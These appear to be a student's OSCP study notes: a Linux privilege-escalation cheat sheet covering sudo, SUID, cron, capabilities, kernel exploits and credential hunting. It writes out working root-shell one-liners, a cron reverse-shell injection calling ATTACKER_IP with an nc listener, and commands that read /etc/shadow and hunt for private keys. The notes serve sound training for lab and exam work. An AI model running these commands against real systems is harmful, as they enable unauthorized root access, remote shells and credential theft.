# 🔐 Linux Privilege Escalation - OSCP Student Notes

**Author:** Sushant Telrandhe  
**Purpose:** Quick-reference privilege escalation methodology for OSCP-style labs and exams.

---

## 🎯 Goal

Escalate from a low-privileged user to root by identifying:
- Misconfigurations
- Weak permissions
- Insecure services
- Vulnerable binaries

---

## 1️⃣ Initial Enumeration

### Current User
```bash
whoami
id
```

### System Info
```bash
hostname
uname -a
cat /etc/os-release
```

### Processes
```bash
ps aux
ps -ef
top
```

### Network
```bash
ip a
ss -tulpn
netstat -tulpn
```

### Environment Variables
```bash
env
```

---

## 2️⃣ Automated Enumeration

Run these scripts and focus on **RED** and **YELLOW** findings.

- `linpeas.sh`
- `linenum.sh`
- `les.sh` (Linux Exploit Suggester)

---

## 3️⃣ Sudo Privilege Abuse

Check current user permissions:
```bash
sudo -l
```

If an allowed binary appears, reference **GTFOBins**.

### Examples:

**Vim:**
```bash
sudo vim -c ':!/bin/bash'
```

**Python:**
```bash
sudo python3 -c 'import os; os.system("/bin/bash")'
```

**Bash:**
```bash
sudo bash
```

---

## 4️⃣ SUID Binary Exploitation

Find SUID binaries:
```bash
find / -perm -4000 -type f 2>/dev/null
```

**Common exploitable binaries:**  
`bash`, `find`, `python`, `perl`, `nmap`, `vim`

### Exploit examples:

**Bash SUID:**
```bash
./bash -p
```

**Find SUID:**
```bash
find . -exec /bin/sh -p \; -quit
```

---

## 5️⃣ Writable Files & Directories

Find writable files and directories to look for misconfigurations or root-owned scripts:

```bash
find / -writable -type f 2>/dev/null
find / -writable -type d 2>/dev/null
```

---

## 6️⃣ Cron Job Exploitation

Check for vulnerable cron jobs:
```bash
cat /etc/crontab
ls -la /etc/cron*
```

If a writable script is found, inject a reverse shell:
```bash
echo "bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1" >> script.sh
```

Start your listener:
```bash
nc -lvnp 4444
```

---

## 7️⃣ Kernel Exploits

⚠️ **Warning:** Use only if simpler methods fail as this can crash the system.

Check kernel version:
```bash
uname -a
```

Search for exploit:
```bash
searchsploit linux kernel
```

Compile & Run:
```bash
gcc exploit.c -o exploit
./exploit
```

---

## 8️⃣ Credential Hunting

Search for plain text passwords in files:
```bash
grep -R "password" / 2>/dev/null
grep -R "pass" /home 2>/dev/null
```

Check account hashes (if readable):
```bash
cat /etc/passwd
cat /etc/shadow
```

---

## 9️⃣ SSH Keys

Look for accessible private keys:
```bash
find / -name id_rsa 2>/dev/null
```

If found:
```bash
chmod 600 id_rsa
ssh -i id_rsa user@localhost
```

---

## 🔟 Linux Capabilities

Check for capabilities (alternative to SUID):
```bash
getcap -r / 2>/dev/null
```

**Exploit example** (Python with setuid capability):
```bash
python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

---

## ✅ Quick OSCP Checklist

- [ ] `sudo -l`
- [ ] SUID binaries
- [ ] Cron jobs
- [ ] Writable files
- [ ] linPEAS
- [ ] Kernel exploit
- [ ] Credentials
- [ ] Capabilities

---

## 🧠 OSCP Mindset

**Enumerate → Analyze → Exploit**

- If stuck, enumerate again.
- Evidence-based exploitation only.

---

